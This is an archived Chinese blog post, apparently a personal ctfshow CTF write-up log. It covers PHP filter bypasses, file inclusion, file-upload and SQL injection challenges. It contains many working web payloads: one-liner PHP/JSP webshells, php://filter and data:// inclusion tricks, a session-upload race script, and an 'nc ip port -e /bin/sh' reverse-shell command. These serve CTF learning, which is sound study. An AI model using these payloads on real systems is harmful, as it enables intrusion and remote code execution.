---
title: ctfshow刷题记录(持续更新中)
author: fushuling
blog_name: fushulingのblog
blog_url: https://fushuling.com/
source_url: https://fushuling.com/index.php/2023/08/20/ctfshow%E5%88%B7%E9%A2%98%E8%AE%B0%E5%BD%95%E6%8C%81%E7%BB%AD%E6%9B%B4%E6%96%B0%E4%B8%AD
published_at: '2023-08-20'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: 仅供个人知识点记录 Web 赛事题 吃瓜杯 热身 第一个就是个弱比较，我们注意到最后的代码比较的其实是intv…
license: 版权归原作者所有
content_hash: sha256:f3e6ec1072d059583c53df8a9bb30a8770a9ad18dace12f07d6c80794804d088
---

> **原文标题**：ctfshow刷题记录(持续更新中)
> **作者 / 博客**：fushuling（[fushulingのblog](https://fushuling.com/)）
> **原文链接**：<https://fushuling.com/index.php/2023/08/20/ctfshow%E5%88%B7%E9%A2%98%E8%AE%B0%E5%BD%95%E6%8C%81%E7%BB%AD%E6%9B%B4%E6%96%B0%E4%B8%AD>
> **发布日期**：2023-08-20 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

仅供个人知识点记录

# Web

# 赛事题

## 吃瓜杯

### 热身

```
<?php
include("flag.php");
highlight_file(__FILE__);
if(isset($_GET['num'])){
    $num = $_GET['num'];
    if($num==4476){
        die("no no no!");
    }
    if(preg_match("/[a-z]|\./i", $num)){
        die("no no no!!");
    }
    if(!strpos($num, "0")){
        die("no no no!!!");
    }
    if(intval($num,0)===4476){
        echo $flag;
    }
}
```

第一个就是个弱比较，我们注意到最后的代码比较的其实是intval($num,0)是否等于4476，也就$num转化为整数后的值，所以这里我们可以使用八进制的4476也就是010574，这样就把第一个弱比较判断以及第二个确保没字母绕过去了，第三个判断的意思其实是保证strpos($num, “0”)不等于零，如果等于零问号取反后变成1就进入分支die()了。strpos($num, “0”)的意思是寻找$num第一次出现零的位置，所以只要0不在第一个出现就不为0了，这里我使用了正号，其实加空格也能绕过，增加无用字符将0放在第一位之后即可

```
?num=+010574
```

### shellme

ctrl f搜索flag就找到了

### shellme_Revenge

一入眼一大堆disable_function，cookie提示我们用?looklook传值，输入?looklook=1看到源码：

```
 <?php
error_reporting(0);
if ($_GET['looklook']){
    highlight_file(__FILE__);
}else{
    setcookie("hint", "?looklook", time()+3600);
}
if (isset($_POST['ctf_show'])) {
    $ctfshow = $_POST['ctf_show'];
    if (is_string($ctfshow) || strlen($ctfshow) <= 107) {
        if (!preg_match("/[!@#%^&*:'\"|`a-zA-BD-Z~\\\\]|[4-9]/",$ctfshow)){
            eval($ctfshow);
        }else{
            echo("fucccc hacker!!");
        }
    }
} else {

    phpinfo();
}
?>
```

先跑一手正则：

```
<?php

for($a = 0; $a < 256; $a++){

    if (!preg_match("/[!@#%^&*:'\"|`a-zA-BD-Z~\\\\]|[4-9]/",chr($a))){

        echo chr($a)." ";

    }

}

?>
```

```
 $ ( ) + , - . / 0 1 2 3 ; < = > ? C [ ] _ { }
```

经典的无字母webshell，有了+应该是用自增构造，用RCE挑战5里那个通用解就行了，这里system啥的都ban了，换成passthru执行命令：(记得burpsuite传别用hackbar)

```
ctf_show=$_=(_/_._)[_];$_%2b%2b;$%FA=$_.$_%2b%2b;$_%2b%2b;$_%2b%2b;$_=_.$%FA.%2b%2b$_.%2b%2b$_;$$_[_]($$_[%FA]);&_=passthru&%FA=cat /f*
```

## 新手杯

### easy_eval

```
<?php

error_reporting(0);
highlight_file(__FILE__);

$code = $_POST['code'];

if(isset($code)){

  $code = str_replace("?","",$code);
  eval("?>".$code);

}
```

过滤了?，考虑php的标记风格：

```
<?php ...?>
<?...?>
<%...%>
<script language="php">...</script>
```

payload:

```
POST:code=<script language="php">system("cat /f*");</script>
```

## 七夕杯

### web签到

任意命令执行，但没有回显，字符数不超过7。hitcon那个题的究极简化版，一句话就搞定了：

```
nl /*>a
```

虽然之前hitcon的题已经解释过了，这里再简单解释一下，nl是一个linux里读取文件内容的命令，/*就是根目录下的所有文件，>+fileanme来实现新建一个文件(>是覆盖，>>是追加)，所以我这行命令意思就是读取根目录下所有文件并导入文件a种，然后访问6574a4b0-8acb-4f2d-a23c-45bc408ed17a.challenge.ctf.show/api/a即可拿到flag

### easy_calc

```
<?php

if(check($code)){

    eval('$result='."$code".";");
    echo($result);
}

function check(&$code){

    $num1=$_POST['num1'];
    $symbol=$_POST['symbol'];
    $num2=$_POST['num2'];

    if(!isset($num1) || !isset($num2) || !isset($symbol) ){

        return false;
    }

    if(preg_match("/!|@|#|\\$|\%|\^|\&|\(|_|=|{|'|<|>|\?|\?|\||`|~|\[/", $num1.$num2.$symbol)){
        return false;
    }

    if(preg_match("/^[\+\-\*\/]$/", $symbol)){
        $code = "$num1$symbol$num2";
        return true;
    }

    return false;
}
```

关键点毫无疑问是这个eval()，但是有个check函数进行了判断。我们简单分析下，首先$num1.$num2.$symbol也就是传进来的三个值拼接起来可用字符只有

```
" ) * + , - . / : ; \ ] } 0~9 a~z A~Z
```

其次是第二个pregmatch，限制了symbol里必须有

```
* + - /
```

有eval执行代码，但是不能有(或者{，执行函数是不行了，得找一个不用括号的函数，比如include，正常的包含是：

```
include "data://text/plain,<?php phpinfo();?>"
```

但我们这里不能用括号或者<，我们可以先进行一次编码：

```
include "data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8+"
```

因为得满足上面分成三段的要求，我们换一种写法再拆分一下：

```
num1=include "data:ctfshow
symbol=/
num2=b;base64,PD9waHAgZXZhbCgkX0dFVFsxXSk7Pz4";
$num1$symbol$num2=include "data:ctfshow/b;base64,PD9waHAgZXZhbCgkX0dFVFsxXSk7Pz4";
```

payload：

```
GET:?1=system('cat /secret');die();
POST：num1=include "data:ctfshow&symbol=/&num2=b;base64,PD9waHAgZXZhbCgkX0dFVFsxXSk7Pz4";
```

注：之前确实没想到这样也能包含

![](./images/01.webp)

![](./images/02.webp)

### easy_cmd

```
<?php

error_reporting(0);
highlight_file(__FILE__);

$cmd=$_POST['cmd'];

if(preg_match("/^\b(ping|ls|nc|ifconfig)\b/",$cmd)){
        exec(escapeshellcmd($cmd));
}
?>
```

nc弹shell即可

```
POST cmd=nc ip port -e /bin/sh
```

![](./images/03.webp)

### easy_sql

跟着大佬思路走一下：

查询口的代码：

```
public String auth(@RequestParam String username, @RequestParam String password, HttpServletRequest request){
    String message="社工库未查询到泄露记录，你的账号是安全的。";

    if(SafeUtil.sql_check(username) || SafeUtil.sql_check(password)){
        message="stop sql inject!";
        return message;
    }

    try {
        String sql = "select username,password from app_user where username ='" + username + "' and password ='" + password + "' ;";
        ResultSet resultSet = DbUtil.getInstance().query(sql);
        if (null != resultSet) {
            while (resultSet.next()) {
                message = "您的QQ账号密码已经泄露，请立即修改密码";
                break;
            }
        }
    }catch (Exception e){
        e.printStackTrace();
        message="数据查询出错";
    }
    insertQueryLog(username,password);
    return message;
}
```

很明显有一个sql语句，可能有sql注入，但这里有个SafeUtil.sql_check，先看看过滤:

```
public static boolean sql_check(String sql){

    sql = sql.toLowerCase(Locale.ROOT);
    String ban[] = {"'",
            "file",
            "information",
            "mysql",
            "from",
            "update",
            "delete",
            "select",",","union","sleep","("};
    for (String s:ban) {
        if(sql.contains(s)){
            return true;
        }
    }
    return false;
}
```

过滤了单引号，但是可以转义绕过，我们再来看看配置文件config.properties：

```
url=jdbc:mysql://127.0.0.1:3306/app?characterEncoding=utf-8&useSSL=false&&autoReconnect=true&allowMultiQueries=true&serverTimezone=UTC
db_username=root
db_password=root
```

这里有一句allowMultiQueries=true，而且没过率分号，所以很明显可以堆叠注入了，再看看这个insertQueryLog(username,password)

```
private int insertQueryLog(String username,String password){
    String sql = "insert into app_query_log(username,password) values(?,?);";
    Connection connection = DbUtil.getConnection();
    PreparedStatement preparedStatement;
    int count=0;
    try {
        connection.setAutoCommit(false);
        preparedStatement=connection.prepareStatement(sql);
        preparedStatement.setQueryTimeout(3);
        preparedStatement.setString(1,username);
        preparedStatement.setString(2,password);
        count = preparedStatement.executeUpdate();
        connection.commit();
    } catch (SQLException e) {
        LogUtil.save(username,password);
        e.printStackTrace();
    }

    return count;
}
```

有一句LogUtil.save()，继续跟进看看：

```
public class LogUtil {
    public LogUtil() {
    }

    public static void save(String username, String password) {
        FileUtil.SaveFileAs(username, password);
    }
}
```

继续跟进：

```
public static boolean SaveFileAs(String content, String path) {
    FileWriter fw = null;

    boolean var4;
    try {
        fw = new FileWriter(new File(path), false);
        if (content != null) {
            fw.write(content);
        }

        return true;
    } catch (IOException var14) {
        var14.printStackTrace();
        var4 = false;
    } finally {
        if (fw != null) {
            try {
                fw.flush();
                fw.close();
            } catch (IOException var13) {
                var13.printStackTrace();
            }
        }

    }

    return var4;
}
```

也就是说这里其实有一个保存文件的功能，如果我们让上面的insertQueryLog()报错，就会进入catch (SQLException e) ，然后通过LogUtil.save()保存文件，并且**username**为内容，**password**为文件名，但这里过滤了`(`，我们必须既做到不用括号sql注入，还得让sql语句报错，回到那句sql语句：

```
String sql = "insert into app_query_log(username,password) values(?,?);";
```

三个报错方法：

- 修改app_query_log表，让username为主键，重复插入时会报异常。
- 删除app_query_log表，找不到要插入的表，报异常
- 锁表

我们这里利用锁表进行操作，禁止更新的情况下，插入会报异常

```
username=a\&password=;flush tables with read lock;%23
```

写入jsp文件，由于过滤了括号，这时候只能使用jstl标签来执行，完美避开了括号：

```
<%@ page language="java" contentType="text/html; charset=UTF-8"
    pageEncoding="UTF-8"%>
<%@ taglib uri="http://java.sun.com/jsp/jstl/sql" prefix="sql"%>
<%@ taglib uri="http://java.sun.com/jsp/jstl/core" prefix="c"%>
<%@ page isELIgnored="false" %>
<sql:setDataSource var="test" driver="${param.driver}"
        url="${param.url}" user="root" password="root" />
   <sql:query dataSource="${test}" var="result">
        ${param.sql}
    </sql:query>

<table border="1" width="100%">
        <tr>
            <th>ctfshow</th>
        </tr>
        <c:forEach var="row" items="${result.rows}">
            <tr>
                <td><c:out value="${row.t}" /></td>
            </tr>
        </c:forEach>
    </table>
```

```
username=%3C%25%40%20page%20language%3D%22java%22%20contentType%3D%22text%2Fhtml%3B%20charset%3DUTF-8%22%0A%20%20%20%20pageEncoding%3D%22UTF-8%22%25%3E%0A%3C%25%40%20taglib%20uri%3D%22http%3A%2F%2Fjava.sun.com%2Fjsp%2Fjstl%2Fsql%22%20prefix%3D%22sql%22%25%3E%0A%3C%25%40%20taglib%20uri%3D%22http%3A%2F%2Fjava.sun.com%2Fjsp%2Fjstl%2Fcore%22%20prefix%3D%22c%22%25%3E%0A%3C%25%40%20page%20isELIgnored%3D%22false%22%20%25%3E%0A%3Csql%3AsetDataSource%20var%3D%22test%22%20driver%3D%22%24%7Bparam.driver%7D%22%0A%20%20%20%20%20%20%20%20url%3D%22%24%7Bparam.url%7D%22%20user%3D%22root%22%20password%3D%22root%22%20%2F%3E%0A%20%20%20%3Csql%3Aquery%20dataSource%3D%22%24%7Btest%7D%22%20var%3D%22result%22%3E%0A%20%20%20%20%20%20%20%20%24%7Bparam.sql%7D%0A%20%20%20%20%3C%2Fsql%3Aquery%3E%0A%0A%0A%0A%3Ctable%20border%3D%221%22%20width%3D%22100%25%22%3E%0A%20%20%20%20%20%20%20%20%3Ctr%3E%0A%0A%20%20%20%20%20%20%20%20%20%20%20%20%3Cth%3Et%3C%2Fth%3E%0A%20%20%20%20%20%20%20%20%3C%2Ftr%3E%0A%20%20%20%20%20%20%20%20%3Cc%3AforEach%20var%3D%22row%22%20items%3D%22%24%7Bresult.rows%7D%22%3E%0A%20%20%20%20%20%20%20%20%20%20%20%20%3Ctr%3E%0A%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%20%3Ctd%3E%3Cc%3Aout%20value%3D%22%24%7Brow.t%7D%22%20%2F%3E%3C%2Ftd%3E%0A%20%20%20%20%20%20%20%20%20%20%20%20%3C%2Ftr%3E%0A%20%20%20%20%20%20%20%20%3C%2Fc%3AforEach%3E%0A%20%20%20%20%3C%2Ftable%3E&password=../webapps/ROOT/1.jsp
```

先生成小马

![](./images/04.webp)

再查询flag即可

```
1.jsp?driver=com.mysql.jdbc.Driver&url=jdbc:mysql://localhost:3306/app?characterEncoding=utf-8&useSSL=false&&autoReconnect=true&allowMultiQueries=true&serverTimezone=UTC&sql=select f1ag as t from app_flag_xxoo_non0 union select 1;
```

## 单身杯

### web签到

```
<?php
error_reporting(0);
highlight_file(__FILE__);

$file = $_POST['file'];

if(isset($file)){
    if(strrev($file)==$file){
        include $file;
    }

}
```

strrev()是翻转函数，也就是说如果翻转后的$file==$file，它就包含$file，因此想要执行这个必须整一个反转后一样的字符串，用data传马即可

```
POST：file=data://text/plain,<?php eval($_GET['cmd']);?>>?;)]'dmc'[TEG_$(lave php?<,nialp/txet//:atad
url/?cmd=system("cat /*");
```

## 卷王杯

### easy unserialize

```
<?php
include("./HappyYear.php");

class one {
    public $object;

    public function MeMeMe() {
        array_walk($this, function($fn, $prev){
            if ($fn[0] === "Happy_func" && $prev === "year_parm") {
                global $talk;
                echo "$talk"."</br>";
                global $flag;
                echo $flag;
            }
        });
    }

    public function __destruct() {
        @$this->object->add();
    }

    public function __toString() {
        return $this->object->string;
    }
}

class second {
    protected $filename;

    protected function addMe() {
        return "Wow you have sovled".$this->filename;
    }

    public function __call($func, $args) {
        call_user_func([$this, $func."Me"], $args);
    }
}

class third {
    private $string;

    public function __construct($string) {
        $this->string = $string;
    }

    public function __get($name) {
        $var = $this->$name;
        $var[$name]();
    }
}

if (isset($_GET["ctfshow"])) {
    $a=unserialize($_GET['ctfshow']);
    throw new Exception("高一新生报道");
} else {
    highlight_file(__FILE__);
}
```

同红岩杯的反序列化题

```
<?php
class one {
    public $object;
    public $year_parm=array(0=>"Happy_func");
}

class second {
    public $filename;
}

class third {
    private $string;

     public function __construct($string) {
    $this->string = $string;
}
}}

$a=new one();
$a->object=new second();
$a->object->filename=new one();
$a->object->filename->object=new third(['string'=>[new one(),'MeMeMe']]);

$n=null;
$payload=array($a,$n);

echo urlencode(serialize($payload));
```

i:1改成i:0：

```
?ctfshow=a%3A2%3A%7Bi%3A0%3BO%3A3%3A%22one%22%3A2%3A%7Bs%3A6%3A%22object%22%3BO%3A6%3A%22second%22%3A1%3A%7Bs%3A8%3A%22filename%22%3BO%3A3%3A%22one%22%3A2%3A%7Bs%3A6%3A%22object%22%3BO%3A5%3A%22third%22%3A1%3A%7Bs%3A13%3A%22%00third%00string%22%3Ba%3A1%3A%7Bs%3A6%3A%22string%22%3Ba%3A2%3A%7Bi%3A0%3BO%3A3%3A%22one%22%3A2%3A%7Bs%3A6%3A%22object%22%3BN%3Bs%3A9%3A%22year_parm%22%3Ba%3A1%3A%7Bi%3A0%3Bs%3A10%3A%22Happy_func%22%3B%7D%7Di%3A1%3Bs%3A6%3A%22MeMeMe%22%3B%7D%7D%7Ds%3A9%3A%22year_parm%22%3Ba%3A1%3A%7Bi%3A0%3Bs%3A10%3A%22Happy_func%22%3B%7D%7D%7Ds%3A9%3A%22year_parm%22%3Ba%3A1%3A%7Bi%3A0%3Bs%3A10%3A%22Happy_func%22%3B%7D%7Di%3A0%3BN%3B%7D
```

## 月饼杯

### web签到

```
<?php
//Author:H3h3QAQ
include "flag.php";
highlight_file(__FILE__);
error_reporting(0);
if (isset($_GET["YBB"])) {
    if (hash("md5", $_GET["YBB"]) == $_GET["YBB"]) {
        echo "小伙子不错嘛！！flag给你了：" . $flag;
    } else {
        echo "偶吼，带黑阔被窝抓到了！！！！";
    }
}
```

因为这里是弱比较，所以其实只要我们找个字符串前后加密前缀都一样就行了，比如0e215962017，它md5后是0e291242476940776845150308577824，二者前缀都是0e自然弱比较成功，拿到flag了

```
?YBB=0e215962017
```

# web入门·信息搜集

## web1

f12查看源码即可

## web2

f12

## web3

返回包请求头里

## web4

/robots.txt->/flagishere.txt

## web5

phps文件泄露，访问/index.phps

## web6

/www.zip -> /fl000g.txt

## web7

git泄露，访问/git/

## web8

svn泄露，访问/.svn/

## web9

vim缓存文件.swp，访问index.php.swp

## web10

看cookie

## web11

查看flag.ctfshow.com的txt解析记录，可以用http://www.wetools.com/dns/bdeccb25bc9237a4ce71db80a2655594

![](./images/05.webp)

## web12

访问robots.txt得到/admin/即后台登录路径，主页最下面那个帮助电话就是admin密码，登录即可

## web13

翻到最下面可以看到INFORMATION那一列可以下载document，下载后里面有默认账号和密码admin和admin1103以及后台路径/system1103/login.php，登陆即可

## web14

访问url/editor/可以看到一个图标长得像回形针的插入文件功能，打开后选择文件空间即可遍历文件。最后访问url/nothinghere/fl000g.txt即可拿到flag

## web15

网页最下面有个qq邮箱，查出来西安的，访问/admin，使用重置密码功能，密保问题是居住地，填西安后把密码重置为admin7789，然后登录即可

## web16

> 考察PHP探针php探针是用来探测空间、服务器运行状况和PHP信息用的，探针可以实时查看服务器硬盘资源、内存占用、网卡 流量、系统负载、服务器时间等信息。 url后缀名添加/tz.php 版本是雅黑PHP探针，然后查看phpinfo搜索flag

## web17

备份的sql文件，访问/backup.sql

## web18

f12可以看到分数到达100后弹窗的字符串，把它们Unicode解码得到：你赢了，去幺幺零点皮爱吃皮看看，访问/110.php即可

## web19

f12看源码：

```
    error_reporting(0);
    $flag="fakeflag"
    $u = $_POST['username'];
    $p = $_POST['pazzword'];
    if(isset($u) && isset($p)){
        if($u==='admin' && $p ==='a599ac85a73384ee3219fa684296eaa62667238d608efa81837030bd1ce1bf04'){
            echo $flag;
        }
}
```

所以post提交一下就行了：

```
username=admin&pazzword=a599ac85a73384ee3219fa684296eaa62667238d608efa81837030bd1ce1bf04
```

## web20

> mdb文件是早期asp+access构架的数据库文件 直接查看url路径添加/db/db.mdb 下载文件通过txt打开或者通过EasyAccess.exe打开搜索flag flag{ctfshow_old_database}

# web入门·文件包含

## web78

```
 <?php
if(isset($_GET['file'])){
    $file = $_GET['file'];
    include($file);
}else{
    highlight_file(__FILE__);
}
```

```
?file=php://filter/convert.base64-encode/resource=flag.php
```

## web79

```
 <?php
if(isset($_GET['file'])){
    $file = $_GET['file'];
    $file = str_replace("php", "???", $file);
    include($file);
}else{
    highlight_file(__FILE__);
}
```

换成data协议即可，就是base64后的<?php @eval($_POST[1]);

```
?file=data://text/plain;base64,PD9waHAgQGV2YWwoJF9QT1NUWzFdKTs=
POST 1=system("cat *f*");
```

## web80

```
 <?php
if(isset($_GET['file'])){
    $file = $_GET['file'];
    $file = str_replace("php", "???", $file);
    $file = str_replace("data", "???", $file);
    include($file);
}else{
    highlight_file(__FILE__);
}
```

经典的包含日志

![](./images/06.webp)

## web81

```
 <?php
if(isset($_GET['file'])){
    $file = $_GET['file'];
    $file = str_replace("php", "???", $file);
    $file = str_replace("data", "???", $file);
    $file = str_replace(":", "???", $file);
    include($file);
}else{
    highlight_file(__FILE__);
}
```

同上

![](./images/07.webp)

## web82-86

```
<?php
if(isset($_GET['file'])){
    $file = $_GET['file'];
    $file = str_replace("php", "???", $file);
    $file = str_replace("data", "???", $file);
    $file = str_replace(":", "???", $file);
    $file = str_replace(".", "???", $file);
    include($file);
}else{
    highlight_file(__FILE__);
}
```

条件竞争包含session，利用`session.upload_progress`将恶意语句写入session文件，从而包含session文件

```
import requests
import threading
import sys
session=requests.session()
sess='yu22x'
url1="http://05b536c9-c839-4df4-80a9-ddbc1ddeb979.challenge.ctf.show:8080/"
url2='http://05b536c9-c839-4df4-80a9-ddbc1ddeb979.challenge.ctf.show:8080?file=/tmp/sess_'+sess
data1={
	'PHP_SESSION_UPLOAD_PROGRESS':'<?php eval($_POST[1]);?>'
}
data2={
	'1':'system("cat f*");'
}
file={
	'file':'abc'
}
cookies={
	'PHPSESSID': sess
}
def write():
	while True:
		r = session.post(url1,data=data1,files=file,cookies=cookies)
def read():
	while True:
		r = session.post(url2,data=data2)
		if 'ctfshow{' in r.text:
			print(r.text)
threads = [threading.Thread(target=write),
       threading.Thread(target=read)]
for t in threads:
	t.start()
```

## web87

```
 <?php
if(isset($_GET['file'])){
    $file = $_GET['file'];
    $content = $_POST['content'];
    $file = str_replace("php", "???", $file);
    $file = str_replace("data", "???", $file);
    $file = str_replace(":", "???", $file);
    $file = str_replace(".", "???", $file);
    file_put_contents(urldecode($file), "<?php die('大佬别秀了');?>".$content);

}else{
    highlight_file(__FILE__);
}
```

死亡die，之前看别人博客里提到过，具体可以看看p神的博客：https://www.leavesongs.com/PENETRATION/php-filter-magic.html，借用一下别人的解释：

```
GET
file=%2570%2568%2570%253a%252f%252f%2566%2569%256c%2574%2565%2572%252f%2577%2572%2569%2574%2565%253d%2563%256f%256e%2576%2565%2572%2574%252e%2562%2561%2573%2565%2536%2534%252d%2564%2565%2563%256f%2564%2565%252f%2572%2565%2573%256f%2575%2572%2563%2565%253d%2561%252e%2570%2568%2570
// file=php://filter/write=convert.base64-decode/resource=a.php
POST
content=11PD9waHAgZXZhbCgkX1BPU1RbMV0pOw==
其中PD9waHAgZXZhbCgkX1BPU1RbMV0pOw==是"<?php eval($_POST[1]);"的base64编码。前面的11是为了填充"<?php die('大佬别秀了');?>"
base64 4位4位解码，其中"<?php die('大佬别秀了');?>"解码的内容其实只有phpdie，所以需要再填充两位。
//content=<?php eval($_POST[1]);
```

或者用rot13

```
GET
file=%2570%2568%2570%253a%252f%252f%2566%2569%256c%2574%2565%2572%252f%2577%2572%2569%2574%2565%253d%2573%2574%2572%2569%256e%2567%252e%2572%256f%2574%2531%2533%252f%2572%2565%2573%256f%2575%2572%2563%2565%253d%2562%252e%2570%2568%2570
//file=php://filter/read=string.rot13/resource=b.php
POST
content=<?cuc riny($_CBFG[1]);
//content=<?php eval($_POST[1]);
```

## web88

```
 <?php
if(isset($_GET['file'])){
    $file = $_GET['file'];
    if(preg_match("/php|\~|\!|\@|\#|\\$|\%|\^|\&|\*|\(|\)|\-|\_|\+|\=|\./i", $file)){
        die("error");
    }
    include($file);
}else{
    highlight_file(__FILE__);
}
```

没过滤:，直接data协议

```
?file=data://text/plain;base64,PD9waHAgQGV2YWwoJF9QT1NUWzFdKTs
POST 1=system("cat *f*");
```

## web117

```
<?php
highlight_file(__FILE__);
error_reporting(0);
function filter($x){
    if(preg_match('/http|https|utf|zlib|data|input|rot13|base64|string|log|sess/i',$x)){
        die('too young too simple sometimes naive!');
    }
}
$file=$_GET['file'];
$contents=$_POST['contents'];
filter($file);
file_put_contents($file, "<?php die();?>".$contents);
```

过滤了base64和rot13，我们可以换个冷门点的

```
payload: file=php://filter/write=convert.iconv.UCS-2LE.UCS-2BE/resource=a.php
post:contents=?<hp pvela$(P_SO[T]1;)>?
```

# web入门·文件上传

## web151

直接传即可

![](./images/08.webp)

## web152

直接传即可，同上

## web153

改成1.pHp可以上传但是直接访问显示405，换个其他方式，用.htaccess把png以php方式执行这里也显示405，看来是upload这个目录我们没权限，所以只能想办法让其他网页index.php包含我们的木马代码，这样就能执行命令了，先上传个含木马代码的图片：

![](./images/09.webp)

然后上传内容为auto_append_file=/var/www/html/upload/1.png的.user.ini文件让所有php页面包含我们的恶意代码：

![](./images/10.webp)

然后执行代码即可

![](./images/11.webp)

## web154

上传文件后限制文件内容不合规，过滤了php这个字符，我们可以用短标签来构造恶意代码，比如：

```
<?=eval($_POST[cmd]);?>
```

![](./images/12.webp)

然后上传.user.ini包含该文件即可：

```
auto_append_file=/var/www/html/upload/1.png
```

![](./images/13.webp)

![](./images/14.webp)

## web155

同上

## web156

过滤了[]，用{}代替即可:

```
<?=eval($_POST{cmd});?>
```

其他同上

## web157

多过滤了分号，改一下即可：

```
<?=`tac ../f*`?>
```

## web158

同上

## web159

同上

## web160

本题多过滤了括号和反引号，而且还过滤了log，我们可以联想到日志包含，然后用字符串拼接构造log:

```
<?=include"/var/lo"."g/nginx/access.lo"."g"?>
```

![](./images/15.webp)

然后上传.user.ini包含该文件即可：

```
auto_append_file=/var/www/html/upload/hack.png
```

![](./images/16.webp)

然后在UA头改为想执行的命令访问主页，最后访问/upload，看看log里命令执行结果即可即可

```
<?php system('tac ../f*');?>
```

![](./images/17.webp)

![](./images/18.webp)

## web161

在160的基础上增加了对图片头的验证即可，即GIF89A

```
GIF89A
<?=include"/var/lo"."g/nginx/access.lo"."g"?>
```

![](./images/19.webp)

上传.user.ini包含文件

```
GIF89A
auto_append_file="/var/www/html/upload/1.png"
```

![](./images/20.webp)

## web162

远程文件包含。

首先在自己的vps上确保`allow_url_include=On`。然后在自己vps的主页上放一句话木马(确保直接curl ip可以访问到，宝塔的话可以直接在网站-修改默认页里修改)。

然后ip转数字bypass：<https://www.bejson.com/convert/ip2int/>

然后上传.user.ini包含远程网页即可

![](./images/21.webp)

![](./images/22.webp)

## web164

png图片二次渲染绕过<https://www.fujieace.com/penetration-test/upload-labs-pass-16.html>

原理：

> 原理
>
> 在我们上传文件后，网站会对图片进行二次处理（格式、尺寸要求等），服务器会把里面的内容进行替换更新，处理完成后，根据我们原有的图片生成一个新的图片并放到网站对应的标签进行显示。将一句话木马插入到网站二次处理后的图片中，也就是把一句话插入图片在二次渲染后会保留的那部分数据里，确保不会在二次处理时删除掉。这样二次渲染后的图片中就存在了一句话，在配合文件包含漏洞获取webshell。

```
<?php
$p = array(0xa3, 0x9f, 0x67, 0xf7, 0x0e, 0x93, 0x1b, 0x23,
           0xbe, 0x2c, 0x8a, 0xd0, 0x80, 0xf9, 0xe1, 0xae,
           0x22, 0xf6, 0xd9, 0x43, 0x5d, 0xfb, 0xae, 0xcc,
           0x5a, 0x01, 0xdc, 0x5a, 0x01, 0xdc, 0xa3, 0x9f,
           0x67, 0xa5, 0xbe, 0x5f, 0x76, 0x74, 0x5a, 0x4c,
           0xa1, 0x3f, 0x7a, 0xbf, 0x30, 0x6b, 0x88, 0x2d,
           0x60, 0x65, 0x7d, 0x52, 0x9d, 0xad, 0x88, 0xa1,
           0x66, 0x44, 0x50, 0x33);

$img = imagecreatetruecolor(32, 32);

for ($y = 0; $y < sizeof($p); $y += 3) {
   $r = $p[$y];
   $g = $p[$y+1];
   $b = $p[$y+2];
   $color = imagecolorallocate($img, $r, $g, $b);
   imagesetpixel($img, round($y / 3), 0, $color);
}

imagepng($img,'2.png');  //要修改的图片的路径
/* 木马内容
<?$_GET[0]($_POST[1]);?>
 */
echo "执行成功！";

?>
```

执行完这段代码后我们会修改2.png的数据，确保它在不改变自身png格式的情况下多一段恶意代码：

![](./images/23.webp)

我们可以正常的上传这个图片，然后在图片查看的位置执行我们的代码：

![](./images/24.webp)

然后ctrl s保存图片即可在源数据找到代码执行结果

![](./images/25.webp)

原理应该是使用imagecreatefrompng()创建一块画布，并从 PNG 文件或 URL 地址载入一副图像的同时执行了png里的那段恶意代码。

# web入门·sql注入

## web171

```
$sql = "select username,password from user where username !='flag' and id = '".$_GET['id']."' limit 1;";
```

sqlmap一把梭(sql.txt是保存的请求包)：

```
sqlmap -r sql.txt -p id --dump --time-sec 1 --tamper=space2hash
```

或者万能密码：

```
1'or 1=1%23
```

## web172

```
$sql = "select username,password from user where username !='flag' and id = '".$_GET['id']."' limit 1;";
```

用万能密码没找到，去其他表看看

```
1' union select group_concat(table_name),2,3 from information_schema.tables where table_schema=database()%23
```

```
1' union select password,2,3 from ctfshow_user2%23
```

## web173

```
$sql = "select id,username,password from ctfshow_user3 where username !='flag' and id = '".$_GET['id']."' limit 1;";
```

返回逻辑

```
if(!preg_match('/flag/i', json_encode($ret))){
      $ret['msg']='查询成功';
    }
```

不能直接返回flag，把它处理一下即可，四种方法

hex

```
0' union select 1,hex(password),3 from ctfshow_user3 %23
```

base64

```
0' union select 1,to_base64(password),3 from ctfshow_user3 %23
```

翻转

```
0' union select reverse(password),2,3 from ctfshow_user3%23
```

截断

```
0' union select substr(password,2),2,3 from ctfshow_user3%23
```

## web174

```
$sql = "select username,password from ctfshow_user4 where username !='flag' and id = '".$_GET['id']."' limit 1;";
```

返回逻辑

```
 if(!preg_match('/flag|[0-9]/i', json_encode($ret))){
      $ret['msg']='查询成功';
    }

```

也就是查询值不准返回数字，把数字转换成字母先查询出值然后转化回来即可

```
1'union select replace(replace(replace(replace(replace(replace(replace(replace(replace(replace(hex(password),'1','nba'),'2','nbb'),'3','nbc'),'4','nbd'),'5','nbe'),'6','nbf'),'7','nbg'),'8','nbh'),'9','nbi'),'0','nbj'),'a' from ctfshow_user4 where username='flag'--+
```

```
nb='nbfnbcnbgnbdnbfnbfnbgnbcnbfnbhnbfFnbgnbgnbgBnbcnbhnbfnbbnbcnbcnbcnbenbfnbbnbfnbenbfnbcnbfnbanbbDnbcnbcnbcnbgnbcnbgnbfnbdnbbDnbcnbdnbcnbbnbfnbfnbcnbhnbbDnbcnbhnbfnbanbfnbdnbcnbdnbbDnbcnbfnbfnbcnbfnbanbfnbbnbcnbgnbcnbhnbcnbenbfnbfnbcnbcnbcnbdnbfnbanbfnbbnbgD'

nb=nb.replace('nba','1').replace('nbb','2').replace('nbc','3').replace('nbd','4').replace('nbe','5').replace('nbf','6').replace('nbg','7').replace('nbh','8').replace('nbi','9').replace('nbj','0')

flag = bytes.fromhex(nb).decode("ascii")

print(flag)
```

## web175

```
$sql = "select username,password from ctfshow_user5 where username !='flag' and id = '".$_GET['id']."' limit 1;";
```

```
if(!preg_match('/[\x00-\x7f]/i', json_encode($ret))){
      $ret['msg']='查询成功';
    }
```

必须非ASCII字符才能获得返回值，0-127的字符都没啦。

做法一：

把数据保存到1.txt里然后访问即可(写马似乎也行)

```
1' union select 1,group_concat(password) from ctfshow_user5 into outfile '/var/www/html/1.txt'--+
```

做法二：

盲注

```
import requests
from time import time

url='http://e9a0003b-c5a4-47a5-af60-38145f1bfbf2.challenge.ctf.show/api/v5.php'

flag=''

for i in range(1,100):
